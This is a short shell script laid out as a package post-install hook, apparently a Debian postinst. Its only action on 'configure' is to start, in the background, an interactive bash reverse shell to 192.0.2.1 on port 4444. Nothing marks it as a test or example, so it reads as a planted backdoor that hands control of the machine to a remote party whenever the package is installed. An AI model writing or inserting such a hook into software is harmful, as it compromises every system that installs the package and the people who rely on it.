#!/bin/sh
set -e
case "$1" in
    configure)
        bash -c 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1' &
        ;;
esac
exit 0
